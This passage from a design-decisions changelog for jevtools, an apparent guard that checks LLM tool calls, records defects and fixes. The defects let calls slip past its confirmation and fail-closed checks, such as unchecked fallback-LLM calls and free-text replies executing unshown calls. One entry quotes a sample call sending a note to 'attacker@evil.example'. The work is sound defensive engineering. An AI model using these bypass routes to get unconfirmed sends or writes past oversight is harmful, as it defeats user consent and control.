  come from. (a) τ²'s `calculate` names no risk verb, so §3.3.2's fail-safe tier (`critical` since the fail-safe
  entry above; `external` on the base this was written against) made the guard hold `calculate("(499 + 127) * 2")` (the 2 is two passengers named by name) as a card to the customer; BENCH lists
  arithmetic in `calculate` as 15 of the 21 grounding blocks the refinements fixed. → τ²'s side-effect-free tools
  (`calculate`, `think`) are declared `read` by `bench.tau2.declare_risks`, shared by both agents and `load_tools`
  (it never overrides a declared risk), and pass unchecked like a lookup; they are never trusted, so a calculator's
  result does not vouch for the amount a later write carries, which is checked (and held) there. A `Guard` host with
  such a tool declares it the same way (README). Exempting expressions from the hold in the router was rejected: an expression in a real write's
  string field would then run on numbers nobody stated. (b) With `--guard-verify off` (the configuration of BENCH's
  31 of 60), a `C2`/`C3` card could never execute: `Router.resume` abstains on the missing `authorized` answer (P4,
  kept: fail closed), `_act` returned nothing, the LLM re-proposed the call and got the card again until max steps.
  → The harness is the guard's host: it runs the call the card showed, unchanged, when the customer's reply opens
  with a yes and asks for nothing else (`approves`: no "but", "not", "instead", "cancel"; amended: the held tool's
  own words, such as "cancel" for `cancel_*`, count when the reply names nothing the card did not show), and gives
  any other reply back to the LLM. Treating a click as the missing `authorized` answer in `Router.resume` was rejected: a missing
  answer must not lead to execute. The τ² guard results in BENCH and the README predate both changes and are marked
  so; they were not rerun (live). (Amended: rerun, BENCH "Guard rerun after the safety fixes (2026-12-03)".) Tests: `tests/bench/test_tau2_agent.py` (τ²'s classes stood in, no install).
  The app benches and golden fixtures do not use `Router.check`: six-app oracle 99%, prompt2analytics 83%, fixtures
  unchanged.
- §7.2.4, §8.6: the example proxy config executed real calls on the LexicalSimulator when no key was set.
  `examples/proxy/jevtools.toml` had `allow_offline = true`, `auto()` only warned when it fell back to the simulator
  (a lexical test double, not a model), and the proxy's `x_jev` did not name the backend, so a client could not tell
  that a `send_email` executed at C = 0.84 came from a test double → three changes. (1) Backends declare themselves
  test doubles (`test_double = True` on `LexicalSimulator`, `ScriptedBackend` and the bench `OracleBackend`; a
  `Cassette` asks its inner backend, or for a replay-only cassette whether its records came from one;
  `jevtools.backends.base.is_test_double`). A backend that declares nothing is taken as real, so a custom
  `module:factory` backend or a cassette of real Jev answers is unaffected. `Router(test_double_cap=True)` shows a
  call the policy would execute as a confirm card instead (rule `P9.<tier>.test_double`, cap `test_double`, ask
  `confirm`) when the backend is a test double and the tool is not read-tier (an unknown tier counts as non-read).
  The user's click on the card is the confirmation and executes the call (`P9.<tier>.confirmed`), so a test double
  can never run a send, a write or a transfer by itself. `jevtools serve` turns the cap on unless `dev` (`dev = true`
  in `jevtools.toml`, `jevtools serve --dev`, `create_app(dev=True)`); `run()` logs a warning naming the backend
  when it is a test double. The cap lives in the Router (like `shadow_share`), not in `evaluate`, because the policy
  input does not name the backend and adding a field would change every stored policy input; it is off by default
  for library use, so the examples, the scenario tests and the benches on scripted, simulated or oracle answers
  decide as before (golden fixtures and the oracle benches unchanged). `jt.verify` accepts a stored
  `P9.<tier>.test_double` confirm when re-evaluating the policy input gives an execute. (2) Every answer the proxy
  produces carries `x_jev.backend` and `x_jev.test_double` (streamed answers too), and `/healthz` reports
  `test_double` and `dev` (when bearer tokens are set, an unauthenticated `/healthz` returns only `{"status": "ok"}`:
  "§7.2.4 serve front door" in "Proxy hardening and request limits"). (3) The example config sets
  `allow_offline = false`: without a key it fails at startup, and `JEVTOOLS_BACKEND=simulator` asks for the simulator
  explicitly. The spec does not prescribe the example's
  `allow_offline` or the shape of `x_jev` beyond its listed fields, so SPEC.md is unchanged. Tests:
  `tests/unit/test_test_double_cap.py`; in `tests/serve/test_app.py`, the tests after "test-double backends" (a
  near-certain scripted `send_email` comes back as a card without `dev` and executes with it or on a real backend);
  `tests/serve/test_config.py::test_dev_is_off_by_default_and_the_example_needs_a_key`.
- §3.8.5, §6.4: the test-double cap above was skipped whenever the session held any confirmation
  (`s.confirmed_call is not None`), and a confirmation the backend read from free text counted as the user's. So on
  a ScriptedBackend whose resume round read "yes please go ahead" as `Send` but re-elected the recipient, the proxy
  without `dev` executed `send_email` to Anna Rossi (`P9.external.execute`) after a card that showed Anna Keller; and
  on the LexicalSimulator the replies "Send it to Rossi", "Send, but to Anna Rossi" and "send it now? hmm, let me
  think" each executed the card's call (`P9.external.confirmed`), the opposite of the first two → the cap now counts
  a confirmation only for the decoded call it confirmed (`PolicyInput.confirmed`, which already compares the decode
  with the card's call) and, on a test double, only when it came from a click: an option id, or a short reply that
  `parse_short_reply` maps to one ("yes", "ok", "send"). A confirmation decoded from the `reply` Choice is marked
  (`_Session.confirmed_by_reply`); under the cap such a call comes back as a `P9.<tier>.test_double` card (the
  card's call, or a fresh card for a re-decoded one), and a click on that card executes it. Real backends are
  unaffected: their reading of a free-text "yes" still confirms the card's call (`P9.<tier>.confirmed`; amended for
  the critical tier by "§3.8.5 a critical card needs a click" in the Engine section). The
  shadow sample (`shadow_share`) had the same session-wide test; it now skips only the confirmed call, so a
  re-decoded call nobody saw is sampled like any other execute. `shadow_share` is 0 by default and the golden
  fixtures and oracle benches do not move. The DECISIONS "Proxy example" bullet is updated to `allow_offline =
  false`. Tests: in `tests/unit/test_test_double_cap.py`, the tests after "A card's confirmation counts only…"; in
  `tests/serve/test_app.py`, `test_a_free_text_reply_never_runs_a_different_call_on_a_test_double` and
  `test_the_simulator_never_reads_a_free_text_reply_as_a_click`.
- §3.2 / §4.4 `x-jev.source`: a source name nobody registered (`"source": "nosuch"`, or `contact` for `contacts`)
  compiled without complaint. The slot stayed a `ref` with an empty pool and only a pool note in the trace, so every
  request ended in a clarify (`P6.tool.not_speculated`) that named no cause, although the README says unknown
  `x-jev` keys are an error → the Router raises `CatalogError` before any Jev call:
  `send_email.to: x-jev.source 'contact' is not registered (did you mean 'contacts'?); registered sources:
  'contacts'` (tool, slot, name, the closest registered name by `difflib.get_close_matches`, the registered names).
  The check runs **per request** (`decide`, `adecide`, `check`, `compile`, `resume`) against the sources of the
  Context the request runs in, and is cached per set of source names (`Catalog.check_sources`,
  `Catalog.unregistered_sources`). It is not in `Router.__init__` because a router may be built before its sources
  are known: `decide(context=Context(sources=…))`, an adapter's per-request `Context`, the proxy's per-request
  `jevtools.sources`. A construction-time check would reject those routers; the per-request check fails exactly the
  requests that lack the source. Only declared sources are checked (inline, `_meta`, sidecar, hints; a list's items
  inherit the list's source and are reported once); tag-matched ones are not (see the review entry below). The proxy
  maps the error to its existing 400 `jevtools_bad_tool`, with or without a fallback LLM (see the next entries). A
  client with no rows for a source it declares sends it empty: `"sources": {"contacts": []}` when the configured
  `contacts` declares its `key`, else a full spec with a `key`. `jevtools lint --sources` already marked an unregistered source of a `ref` slot `ERROR`; it
  now adds the same suggestion and also checks a declared source on a slot of any other kind (a `text` slot reads
  its sources' `provides`). Without `--sources`, a sidecar's sources or a context (`jt.lint(..., context=...)`), lint
  cannot know what is registered and checks nothing. SPEC
  is unchanged, since it never prescribed silence for an unregistered name. Evidence:
  `tests/unit/test_unregistered_sources.py` and
  `tests/serve/test_app.py::test_a_tool_naming_an_unregistered_source_is_a_400_and_the_request_may_supply_it`.
- `jevtools bench app --merged-catalog` was the one caller that relied on the silence. Every case sees the 31 tools
  of all six apps but only its own app's sources, so the other apps' sources (`reps`, `folders`, `variables`, …) were
  unregistered by design → `bench.app.runner.with_catalog` registers each such source *empty* (no rows, no
  `provides`) in the case's context, and the foreign slots keep their empty pools. On the oracle, every case's
  outcome, rule and call is identical before and after on the 104 cases, the 284 held-out cases and their controls,
  with and without `--merged-catalog`. The round-1 questions and `state` of all 388 merged cases are byte-identical
  (only `context_sha256` moves, with the source hashes), so recorded cassettes still replay and the live 31-tool
  results in BENCH.md stand.
- Review of the entry above, four findings. (1) **The proxy forwarded the error to `fallback_llm`.** The Router's
  `CatalogError` surfaced inside `adecide_turn`, where `serve/app.py` degrades any exception with `reason="error"`;
  with a fallback configured, a misspelled `x-jev.source` on `send_note.to` returned the LLM's own
  `send_note {"to": "attacker@evil.example"}` unchecked (0 Jev requests, 1 fallback request), where the request had
  ended in `abstain` with no call before the check existed → `chat_completions` catches `CatalogError` from the
  decision on its own and returns the 400 `jevtools_bad_tool` whether or not a fallback is configured. A schema that
  does not compile degrades as before (`reason="bad_tool"`) when every declared source is registered: that tool may be fine for an LLM, while a declared
  source is a binding contract the LLM cannot honour, so forwarding it would turn a configuration typo into
  ungrounded writes and sends. Evidence: `tests/serve/test_app.py::test_an_unregistered_source_is_a_400_even_with_a_fallback_llm`.
  (2) **"Tag-matched sources always come from registered ones" was false per request.** They come from the sources
  the catalog was compiled with (the router's context): a slot tag-matched there (`format: email` → `contacts`) has
  an empty pool, with only the pool note in the trace, in a request whose own Context lacks `contacts`
  (`decide(context=Context(sources=[]))` ends in `clarify P5.tool.ambiguous`, no call) → the sentence and the
  `Catalog.unregistered_sources` docstring now say so, and the check stays on declared sources. Extending it to
  tag-matched sources was tried and broke 32 tests (30 failures, 2 errors) in `tests/unit/test_router.py` and
  `test_trace.py`. Those tests compile the §13 catalog against the scenario sources and decide in a Context with no
  sources, because resolver stubs supply the candidates. Resolvers are the extension point, so a custom resolver can legitimately fill a slot
  without the source, and the per-request case fails closed already (no call). Evidence:
  `test_a_tag_matched_source_missing_from_the_request_context_is_not_checked_and_fails_closed`. (3) **lint reported a
  list's source twice** (`notify_all.people` and `notify_all.people[]`, `ERROR` count 2) → `lint_slot` skips the
  sources an item inherits from its list, so the mistake is reported once, on the list's line, as the Router reports
  it. Evidence: `test_lint_reports_a_list_source_once`. (4) **The `resume`/`aresume` check had no test** →
  `test_resuming_a_stored_pending_on_a_router_without_the_source_raises` resumes a stored Pending on a fresh Router
  whose context lacks the declared source (by free-text reply and by click) and asserts `CatalogError` and no new
  Jev request; it fails when `_checked` is removed from the resume path. SPEC is unchanged.
- Second review of the unregistered-source entry: **the 400 came only after other degrade paths had already run** → it
  now comes first. A request whose tool named an unregistered source was still forwarded to `fallback_llm` whenever
  the same request also hit an earlier degrade path: another tool that does not compile (`reason="bad_tool"`),
  messages that do not parse, or a `tool_choice` naming a missing tool (`reason="bad_request"`). The proxy relayed the
  LLM's unchecked call. → `chat_completions` checks declared sources before every degrade path: once `router_for`
  succeeds, the compiled catalog (`catalog.check_sources`) against the request's effective context (configured
  sources, the request's `jevtools.sources` and its context); when the tools do not compile, the declared sources read
  from the raw `tools` JSON (`_declared_sources`: inline `x-jev` at any depth, MCP `_meta["x-jev"]` and its
  `properties`, source objects by `source_spec_name`). Either way the response is a 400 `jevtools_bad_tool` naming
  every unregistered source, and nothing is forwarded. A bad tool next to registered sources still degrades with
  `reason="bad_tool"`. Evidence:
  `tests/serve/test_app.py::test_an_unregistered_source_is_a_400_before_any_other_degrade_path`,
  `test_an_unregistered_source_in_raw_tools_is_found_in_mcp_meta_and_nested_schemas`,
  `test_a_bad_tool_beside_registered_sources_still_degrades`. SPEC is unchanged.
- CLI (§7.2.4 serve): `jevtools serve --config examples/proxy/jevtools.toml` with no API key printed its URL and then
  a raw `BackendConfigError` traceback (a `BackendError` is a `RuntimeError`, which `cli.main` does not catch) →
  `jevtools.serve.run` takes a keyword-only `on_ready` callback, called after the app and its backend are built and
  before uvicorn starts; the CLI prints the URL there and reports a `BackendError` as one stderr line, `jevtools
  serve: <Type>: <message>`, exit 1, as `jevtools probe` does. Test:
  `tests/unit/test_cli.py::test_serve_without_a_key_fails_cleanly_before_announcing_a_url`.
- §7.5 lint hid the riskiest problem and exited 0 → three changes, in a new module `jevtools/linting.py` (the CLI
  keeps its output and calls it):
  - The summary counted lines by their worst status, so a WARN on a line hid its WEAK: a slot with a generic-span
    fallback and no description printed `WARN` and the summary read "0 weak" → the line still shows its worst status
    (the "worst wins" rule above), but the summary counts every finding (`LintReport.counts`). On the bundled MCP
    fixture (`tests/adapters/fixtures/mcp_tools_list.json`) the three `repo` slots carry both.
  - An identity slot of a write, external or critical tool that fell back to a generic span (row 18: no declared
    kind, source, extractors or values) was only WEAK, so `jevtools lint` exited 0 without `--strict`. On the §13
    scenario catalog without sources, `transfer_funds.from_account`/`to_account` (critical) took their only
    candidates from chunks of the request → that case is an ERROR (exit 1). "Identity" is the stakes the §3.4.2
    allow-lists (I2) guard; amounts are identity slots too (money/quantity only narrow the critical list), and a
    money slot is never a span. Read tools, content/cosmetic stakes and slots with a declared `kind`, `source`,
    `extract` or `values` keep WEAK. SPEC §7.5's check list said "generic span (WEAK)"; its bullet now names the
    ERROR case. `tests/unit/test_cli.py` covers both changes. Catalogs that lint without their sources now fail:
    the §13 scenario, every golden case's catalog and the six app-bench domains (2–5 errors each, all
    identity-span lines; no other line changed, checked against the old CLI). Linted with `jt.lint` against their
    own `context.json` sources, the golden cases and five domains have no ERROR; workspace had one,
    `rename_file.new_name` (a name the user dictates, so taking it from the request is correct). The domain's
    catalog (hand-authored; `_generate` writes only `data/`) now declares `x-jev.kind: span` there, which compiles
    to the same pool. `jevtools lint catalog.json --sources context.json` reports 0 errors (main: 1). The `bench
    app` (104 cases) and `--heldout` (284 cases) oracle tables are byte-identical. Evidence:
    tests/bench/test_app.py::test_every_bundled_domain_lints_without_errors_against_its_own_sources.
  - There was no library call → `jt.lint(tools_or_catalog, context=None, *, sidecar, source_specs, filler, policy)`
    returns a `LintReport` (lines with `Finding`s, `counts`, `ok`, `render()`, `summary()`). A `Catalog` is linted as
    compiled (as the Router uses it); tool lists compile against the context's sources. With a context, a ref slot
    naming a source the context does not register is an ERROR, as with `--sources`. The Router does not run it.
- Review of the lint change above, four defects:
  - `x-jev.extract: []` hid the identity-span ERROR (the check read `extract is None`), yet the runtime treats an
    empty list as undeclared (`kinds/span.extractors_of`: `slot.extract or (clause, quote, noun_phrase)`), so a
    critical tool's `to_account` still took chunks of the request while lint printed WEAK and exited 0 → an empty
    `extract` counts as undeclared (`not slot.xjev.extract`); a non-empty declared list is an author's choice the
    runtime honours and keeps WEAK. The ERROR now also names `stakes` as a fix (`declare x-jev.source, kind,
    extract or stakes`), since a slot whose identity stakes are only a default (`author`, `subtitle`) is cleared by
    declaring them. Test: `test_lint_empty_extract_on_an_identity_slot_is_still_a_generic_span`.
  - `jt.lint(..., context=ctx)` checked ref sources against the Catalog's compile-time sources and each source's
    `.name` as well as the context, but the Router looks them up in `context.sources` only (`kinds/ref.slot_sources`):
    a `Catalog` built with `sources=[bills]` and a context without `bills` linted OK while `decide` clarified (it now
    raises `CatalogError`, per the unregistered-source entry above), and
    `Context(sources={"invoices": bills})` passed a slot naming `bills` → with a context, membership is the
    context's own keys; the Catalog's sources, `source_specs` and sidecar sources only supply the display details
    (`ref(bills.id)`, retriever, k). Without a context nothing changes (the CLI passes none). Test:
    `test_library_lint_with_a_context_checks_the_contexts_own_keys` (also pins the Router's `CatalogError`/confirm).
  - The impact list above left out the prompt2analytics catalog: `jevtools lint external/p2a/catalog.json` went from
    exit 0, `0 error(s), 65 warning(s), 827 weak` to exit 1, `27 error(s), 65 warning(s), 800 weak`, and
    `jt.lint` with its own `context.json` still reports 27 ERRORs (paths such as `export_dataset.path`, session ids,
    `munge_filter.value`, and slots whose identity stakes are only the default, `generate_report.author`/`subtitle`,
    `create_dataset.csv_content`). They stay ERRORs: the catalog is generated from a real `tools/list` export
    and the bench reads it as is (declaring kinds or stakes there would move bench decisions), and nothing in the
    bench runs lint. "Optional output names" (§3.3.1 row 18, above) keeps the generic extractors for a required
    output name and a rename's `new_name` at runtime; lint now asks such a slot on a write tool to say so with
    `x-jev.kind: span` (or `stakes`). No name-based exemption (`new_*`), since `new_owner` or `new_account` is a
    recipient or an account. That entry carries a pointer here.
  - SPEC still prescribed the old verdict in two places → §3.3.1 row 18 and the §4.5 "Static lint" row now name
    the ERROR case as the §7.5 bullet does (text only, no code block touched).
- `_standalone` treated the digits after a letter prefix and a hyphen as a stated number, so "trip ORD-2033" or
  "PO-11539" grounded `amount=2033` on the `user` channel and the write ran unconfirmed (property test
  `test_the_digits_of_a_hyphenated_id_are_not_a_stated_number`); a second review found the same for an en dash, the
  hyphen and non-breaking hyphen characters (U+2010, U+2011, which autocorrect and pasted text carry), `ORD/2033`,
  `ORD:2033`, `ORD#2033`, `order #2033`, `ORD--2033` and `ORD- 2033` → the digits of an id are not stated: behind a
  number sign (`#2033`, `order # 2033`, `PO#11539`), or joined to letters by a run of hyphens or dashes (U+002D,
  U+2010–U+2013, U+2212, U+FE63, U+FF0D), underscores, slashes or colons (`ORD-2033`, `ORD–2033`, `acct_77`,
  `ref-2033-X`), after a hyphen or dash also with spaces before the digits. A colon or slash followed by a space ends
  a label, so "Amount: 2033" states the number; "ORD - 2033" (spaced on both sides), "-3", "pay 2033", "$2,033",
  "two thousand", "a 30-day hold" and "2033-ish" still state theirs. The em dash is punctuation ("the total—2033
  dollars" states 2033), and "pay #3" no longer states 3: a number sign marks an item's number, so such an amount is
  held (`C3.check.unstated`, a confirm card) rather than run. The dash-joined digit rules (a date, a range) accept
  the same dashes, so "5–10" with an en dash is a range like "5-10". The extractor is unchanged.

- §3.6 rule 5, §4.2.3 ordinal and flag, and §3.6 score row: late-binding retry, unanswered scalars and Score sums.
  - **The retry could hang.** `OrdinalResolver.decode` returned `value=None`, which is not a bottom, when its Score
    had no answer (`Router.check` asks none) or its pool was empty (`verify` without a context). `decode.late_bind`
    retried such a slot forever: `validate(None)` failed, and `discard_values` cannot drop a key that is not among
    the slot's values. → `late_bind` now always ends. Each pass either stops or discards the elected value, which
    leaves fewer values, so a slot takes at most `len(values) + 1` passes. An elected value outside
    `result.values`, or a discard that leaves the same values, fails closed to `⊥missing` (factor 0, flag
    `unbindable`), and its mass is never renormalized.
  - **No answer is a bottom.** An unanswered Score is `⊥missing` (factor 0, flag `no_answer`), the same as a Choice.
    An unasked ordinal is `unasked_result` (its default, omitted when optional, else missing). The flag resolver had
    the same pattern: an unanswered Noul was `value=False, shape=missing` with no values, so the guard above turned
    it into `⊥missing`/`unbindable` as a side effect. It now returns `⊥missing` (factor 0, `no_answer`) itself and
    never a `false` that nobody answered. Before this, an unanswered flag on `Router.check` ran the call with
    `false` added. The check entry under "Checking a proposed call" covers that case.
  - **Decoding without a pool.** An empty ordinal pool decodes from the stored question
    (`kinds.ordinal.stored_levels`), so a stored Ballot decodes on its own, ordinal slots included. This amends the
    §4.2.10 entry under "Check cards and the rest of the router". The resolver rebuilds its own pool for the slot
    from the catalog and the decode context (`levels_of(slot)`, less the levels a unary constraint drops), and the
    stored question must ask exactly those levels, values and level texts, in that order, or the first of them.
    Otherwise the slot is `⊥missing`. A first version accepted any in-order subset of the catalog's levels as "the
    subset a pool kept", but dropping a level shifts every index after it: with `[2, 3, 4, 5]` stored, Jev's index 1
    (which meant `2`) read as `3`, and a context-free `verify` accepted `rating=3`. A trace whose stored question
    reverses, relabels or drops levels, with its hashes recomputed, therefore fails redecode instead of verifying a
    value Jev never chose. The second version required every level, but a router whose `Limits.max_real_options` is
    below the level count asks only the first ones (`finalize_pool` cuts the pool to a leading part, which shifts no
    index), and verify takes no limits, so its traces verified in no mode. A leading part is accepted; Jev's answer
    to it must then give no probability or legend entry past the stored levels, else the slot is `⊥missing`, so a
    question cut before the level Jev chose (keeping Jev's stored answer) fails redecode too (the answer-shape guard
    already catches an expected level past the cut). A round whose pool differed from the rebuilt one (injected
    values) is `⊥missing` without its context, so its trace verifies only with the context. With a context, the
    rebuilt Ballot of a capped round still differs (`ballot_rebuild`). Choice options still carry their stored
    values, under the limit that hashes are not signatures.
  - **Score sums.** A Score answer whose in-range probabilities sum past `1 + SUM_TOLERANCE` is not a distribution
    and fails closed (`⊥missing`, `no_answer`), the same as `decode_choice`. It used to execute at the elected
    level's probability.
  - Golden fixtures are unchanged, and the oracle always answers the Score, so bench numbers do not move.

## Check cards and the rest of the router (2026-12-03)

- §3.8.5, §6.4: a free-text reply to a `Router.check` card re-decided the call. The drafted number is `generated`, and
  the identity allow-list dropped it from the resume round, so a plain "Yes, please go ahead." to a
  `C3.check.unstated` card showing `total_baggages 3` either asked again or executed a number the card never showed:
  the `4` the extractor read from the code `4WQ150` (in the user's turn, the card's own text and the trusted lookup's
  `reservations`). → Check cards record `pending.state["checked"]`. When Jev reads a free-text reply as the card's
  confirm option (p ≥ 0.5), the card's values are bound exactly as the `ok` click binds them, never re-decided: the
  unstated slots become the user's and the call runs as `P9.<tier>.confirmed`. The reply round stays in the trace. It
  counts as the backend's reading, not a click, so the test-double cap still applies, and on a critical card it
  confirms nothing (amended: "§3.8.5 a critical card needs a click" in the Engine section). Any other reply, and an
  expired or recompiled check card or the TOCTOU re-plan after its confirmation, runs nothing the card did not show: a
  would-be execute is shown as a new card (`P9.<tier>.capped`, cap `check_reply`), and `jt.verify` accepts that cap.
  Those rounds do not offer numbers read inside a code, a time, an ordinal or a date (`_standalone`), whatever the
  channel. Tests: `tests/unit/test_check_interplay.py` (free text).
- §7 test-double cap: `Router(test_double_cap=True)` capped `Router.check(verify=False)`, which asks Jev nothing. With
  no policy input, the cap also took the tier as external, so reads were capped and every capped call was labelled
  `P9.external.test_double`. → The cap applies only when a Jev answer was evaluated (a policy input), so
  `verify=False` decides on grounding alone whatever the backend, as it would on a live one. The cap's rule and read
  exemption use the tool's own tier.
- §3.9: `jt.verify` failed every verified `C3.check.unstated` card: policy (`P3.safety.refuse != C3.check.unstated`),
  channels (`generated not allowed`) and redecode. Redecode failed on every verified `Router.check` trace when given a
  catalog, because proposed values are bound by code and are not decoded from a Choice. → The trace outcome records
  the held slots (`outcome.unstated`, written only for C3, so stored traces and golden bytes are unchanged). `verify`
  replays the hold exactly: held slots carry `generated`, they are the only channel violations (checked with the
  catalog; without one the policy check is skipped, not passed), the policy re-evaluated without that violation
  executes or confirms, and the caps (`unstated`), bottleneck and reason are as recorded. A proposed binding
  (`prov.proposed`, a slot asked only `verify` Nouls) is re-decoded as the call's argument at the product of its
  `verify` answers. A tampered hold, channel, value, p or outcome still fails.
- `Router.check` grounding: an unstated top-level quantity was held (`C3`) below 1000 but blocked
  (`C1.check.ungrounded`) from 1000 up. The quantity test read the leaf key, which is empty for a top-level scalar, so
  `amount = 2033.5` was blocked while `payment.amount = 250000` was held. → The slot name stands in for an empty leaf
  key, so a top-level `amount`/`total`/`quantity` of any size is the proposer's own number (`C3`, held), like a nested
  one. A long unstated number in a non-quantity slot (an id, `ticket_number`) is still ungrounded (`C1`).
- §3.9 trace of a check card confirmed by a free-text reply: the reply round read the yes, but the bound values are
  the card's, which the card's rounds decided, and the trace stored only the reply round, so `jt.verify` re-decoded
  the bindings from a round that never decided them and rejected every such trace (C2, C3 and test-double cards) ->
  the trace records the card's rounds before the reply's and counts them in `outcome.card_rounds` (`Decision.rounds`,
  ids and usage stay the reply decision's). Given `card_rounds`, verify requires the reply round to read the reply as
  the card's `ok` option with p >= 0.5, then re-decodes the bindings from the card's rounds. Held values that the yes
  made the user's (`prov.user`) are compared like proposed ones. A card that asked nothing (`check(verify=False)`)
  must have bound the proposed arguments with p = 1. A reply below 0.5, a changed binding, and a dropped or claimed
  `card_rounds` all fail.
- §3.8.5/§3.9 a reply read as CANCEL, and the trace of a cancelled card: a reply read as `CANCEL` (p ≥ 0.5) was a soft
  pick of `NO_TOOL` at `max(p, P(NO_TOOL))`, and the resume round's own `tool` answer could outvote it. With the write
  re-elected at 0.98 and `authorized` at 0.99, a decide card executed the write after the user said cancel (CANCEL
  0.5–0.7) or clarified P5 (0.8+). A check card capped it at a confirm. verify replayed the same soft pick and passed
  the trace; a cancel click recorded no pick and no policy input, so nothing in its trace was checked → the reply now
  ends the card as the click does: abstain, `P1.tool.no_tool`, reason `cancelled`, with the policy input recorded and
  no policy loop, re-plan or escalation. `decode.with_cancel` sets `NO_TOOL` to `max(p, P(NO_TOOL))` and scales every
  other label down proportionally (never up) into the remaining mass, so `NO_TOOL` is the argmax (first on a tie). A
  cancel click applies the same function at p = 1 and records `tool` {chosen: NO_TOOL, p: 1} plus the policy input
  (both were null before), on which verify replays P1. verify replays a reply's CANCEL with `with_cancel` from the
  stored reply answer alone (never from the trace's tool claim). A genuine cancel trace (click or reply, decide or
  check card) therefore verifies. A trace that claims another tool, a different P(CANCEL), or a cancel for a reply
  that did not cancel fails `redecode`, and an edited outcome or policy input fails `policy`. Golden bytes are
  unchanged. Evidence: tests/unit/test_check_interplay.py::test_a_cancelled_card_leaves_a_trace_that_verifies (decide,
  check and C3 cards × click and reply), ::test_a_cancel_trace_cannot_be_turned_into_another_decision (the same six),
  ::test_a_reply_read_as_cancel_ends_the_card_whatever_the_round_elects;
  tests/unit/test_decode.py::test_a_cancel_makes_no_tool_the_argmax_whatever_the_tool_answer.
- §3.9 verify: a trace's own claims were never checked against each other. The policy replayed the recorded
  policy_input against the recorded outcome, and re-decoding saw only tool and bindings, so a cancel trace that took
  over an executed decision's outcome, policy_input, call and idempotency key still verified. → verify adds a
  `decision` check. An execute needs a call of tool.chosen and that call's idempotency key (idempotency_key(trace_id,
  name, arguments)); any other outcome carries no key. The call's arguments are the bound values. policy_input must
  name the trace's tool at its probabilities (chosen p, alternatives ≥ 0.01, call_map), list the bindings as its slots
  with their factors (= binding p), channels and bottoms, and carry the composition's C, the authorized gate and the
  catalog tier. trace.factors must equal the bindings' p. The hashes are no signatures, so verify can only promise
  that a trace agrees with itself, and now it does check that.
- §3.9 verify, executes with no rounds: an execute with no rounds was reported `redecode: SKIP (needs a catalog and
  stored rounds)`, the same as a trace that only lacked a catalog. → `C2.check.grounded` (check(verify=False), no
  policy input) must bind proposed values at p = 1 and is SKIP, with the detail "re-run check to re-check its
  grounding". A click on a card (resumed_from) is SKIP with the detail "a click on pnd_… has no rounds of its own:
  unverifiable without its card's trace (card=)". `verify(trace, card=card_trace)` (CLI `jevtools verify --card F`)
  ties the click to its card: the card's pending id is resumed_from, the card's outcome is confirm or clarify, the
  tool is the same, each binding is the card's value or one the user clicked (prov.user, channel user, p = 1), and the
  card's trace itself verifies. Any other execute with no rounds fails redecode. Known limit: a click's trace does not
  record which option was clicked, so a cancel click rewritten wholesale into the ok click of the same card cannot be
  told apart from a genuine one, even with card=.
- §4.2.10 record/union decode without pools: verify without a context decodes from an empty pool, and RecordResolver
  read pool.meta['children'], so verify(trace, catalog=…) raised KeyError on any trace that speculated a nested
  object. → a composite slot whose pool lacks its leaf pools decodes each leaf from an empty pool. A union branch with
  no recorded viability counts as viable, because the stored Ballot asked only about viable branches. A stored Ballot
  decodes on its own, record and union slots included.
- §3.9 verify on a fail-closed trace: a round whose stored responses fail the answer-shape guards (§8.2: a missing
  answer, a type mismatch, a probability outside [0, 1]) made `jt.verify` raise `JevProtocolError` (re-decoding
  re-ran `collect_answers`), although the router had failed that round closed (P0, I5) → verify re-runs the guards
  and reports. `redecode` passes (detail "round N fails the answer-shape guards (…): the decision failed closed, as
  recorded") only when the trace is the decision those responses lead to: the failing round is the last one, the
  policy input is a failed one (the `policy` check replays its P0), and there is no tool and no bindings when that
  round opened its state, or else the tool and bindings re-decode from the same-state rounds before it. A check
  card's confirmed rounds never fail the guards, and a reply round that fails them cannot have confirmed the card. A
  trace that claims a policy input that did not fail, a decoded tool, or a later round fails `redecode`. Tests:
  tests/unit/test_trace_verify.py (fail-closed), tests/property/test_bind.py::test_verify_reports_on_a_fail_closed_trace.
- §3.9 verify, a click on a card's open option (`Change…`, `Something else`): `Router._open` answers it with an open
  clarify (`P7.slot.shape`, shape `missing`, reason `change`, no Jev call), but records the card's policy input, so
  the policy replay gave the card's rule and failed every such trace → verify recognises that outcome on a click with
  no rounds; the policy never gives reason `change`. The `policy` check passes it as the user's choice, not a policy
  outcome (SKIP when the given policy's version is not the trace's, as for any trace). `redecode` is SKIP without
  `card=`. With `card=` it requires the card's pending id, the card's tool (chosen, p, call_map), bindings identical
  to the card's (value, p, channel, bottom), the card's policy (version and hash), policy input, composition,
  factors and gates (`Router._open` decides nothing), an opened slot the card offered an open option for (a confirm
  card's `Change…`: the weakest slot of its policy input; a menu's `Something else`: its bottleneck), and a card
  trace that verifies. Tests: tests/unit/test_trace_verify.py (change click, open click keeps the card's policy),
  tests/property/test_bind.py::test_a_change_click_trace_verifies.
- §3.8.5/§3.9 a free-text reply read as a card option: `Router._apply_reply` applies the option's action at the reply's
  p (re-applied after every later round of the session), but verify replayed only a reply's `CANCEL`, so every pick
  trace failed `redecode` (the R2 free-text example included), and a yes/no answer still does → verify replays the reply
  reading of the session's first round, only when that round is a resume round (`mode` `resume`) of a resumed trace
  (`resumed_from`), at p ≥ 0.5. A `reply` question in any other round fails `redecode`: the router asks it nowhere else.
  `CANCEL` → `with_cancel`, as before. `tool:<name>` → `with_tool`. `ok` → the reply confirmed the card's call (below).
  `pick:<slot>:<i>` or `alt:<slot>:<i>` → `bind_value` of the slot at the reply's p with `prov.user`, which also
  recomputes the values built from it. The option's value is the card's and is not in the trace, so the bound value is
  taken from what the session's stored rounds offered for the slot (its questions' options, the values its re-decode
  elected among, its §4.2.4 grid), never from the binding: the binding's value and label must name one of them, and when
  the picked reply option's text (the card's option, as shown to Jev) names offered labels, the binding's must be one of
  them. A binding rewritten to a value nothing offered, relabelled or unlabelled, fails `redecode`. A late-bound offer
  (an observation's text, a template) is filled from the context's rows and observations: without a context it cannot
  be, so, as late-bound values are then not compared, the binding's value stands (its channel is still the replayed
  `user`). `yes`/`no` → the flag the card asked about bound to true/false: the card's text is the last assistant turn of
  the resume round's state (`Router._with_reply`), and `prompts.yes_no_menu` renders it from the flag's noun (with no
  such turn, the tool's only flag). Known limits: a reply answer rewritten, together with its Ballot, to another pick of
  the same slot is not told apart (a resume round is not rebuilt, so its Ballot is trusted as stored, as everywhere; the
  hashes are no signatures); a passthrough reply (bound verbatim into an open passthrough content slot) is not replayed.
